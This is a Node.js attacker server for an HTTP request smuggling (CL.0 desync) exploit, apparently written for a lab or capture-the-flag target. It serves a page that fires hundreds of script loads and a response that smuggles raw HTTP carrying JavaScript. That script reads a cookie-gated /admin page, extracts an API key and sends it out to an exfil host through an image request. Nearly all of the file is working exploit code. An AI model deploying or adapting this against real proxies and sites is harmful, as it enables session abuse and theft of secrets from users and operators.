// Attacker origin (would be your public tunnel in the real exploit).
// Serves: /start (orchestration page) and /p (the CL.0 smuggle carrying attacker JS).
const http = require('http')

// attacker JS that runs same-origin on the proxy origin P, reads cookie-gated /admin, exfils the 16-hex key
const EXFIL = process.env.EXFIL || '127.0.0.1:4555'
const JS =
  "if(!window.__p){window.__p=1;" +
  "fetch('/admin',{credentials:'include'}).then(r=>r.text()).then(t=>{" +
  "var m=t.match(/api-key\">([0-9a-f]+)/);" +
  "new Image().src='http://" + EXFIL + "/leak?k='+(m?m[1]:'NONE')+'&l='+t.length;" +
  "}).catch(e=>{new Image().src='http://" + EXFIL + "/leak?err='+e;});}"

// The smuggled raw HTTP response (becomes the response to the NEXT request on the poisoned socket)
const SMUGGLE =
  'HTTP/1.1 200 OK\r\n' +
  'Content-Type: application/javascript\r\n' +
  'Content-Length: ' + Buffer.byteLength(JS) + '\r\n' +
  '\r\n' + JS

const N = parseInt(process.env.N || '300', 10)
let tags = ''
for (let i = 0; i < N; i++) tags += `<script src="/view/expl/p?i=${i}"></script>\n`
const START = `<!DOCTYPE html><html><head><meta http-equiv="refresh" content="6"></head><body>desync\n${tags}</body></html>`

http.createServer((req, res) => {
  const u = new URL(req.url, 'http://x')
  if (u.pathname !== '/leak') console.log('[req]', req.method, req.url)
  if (u.pathname === '/leak') {
    console.log('[LEAK]', u.search)
    res.writeHead(200, { 'content-type': 'image/gif', 'content-length': '0' })
    return res.end()
  }
  if (u.pathname === '/start') {
    res.writeHead(200, { 'content-type': 'text/html' })
    return res.end(START)
  }
  if (u.pathname === '/p') {
    // proxy will blank our headers to CL:0 but pipe THIS body -> the body desyncs onto the socket
    res.writeHead(200, { 'content-type': 'application/javascript' })
    return res.end(SMUGGLE)
  }
  res.writeHead(404); res.end()
}).listen(4555, () => console.log('attacker on :4555  (N=' + N + ', JS bytes=' + Buffer.byteLength(JS) + ')'))
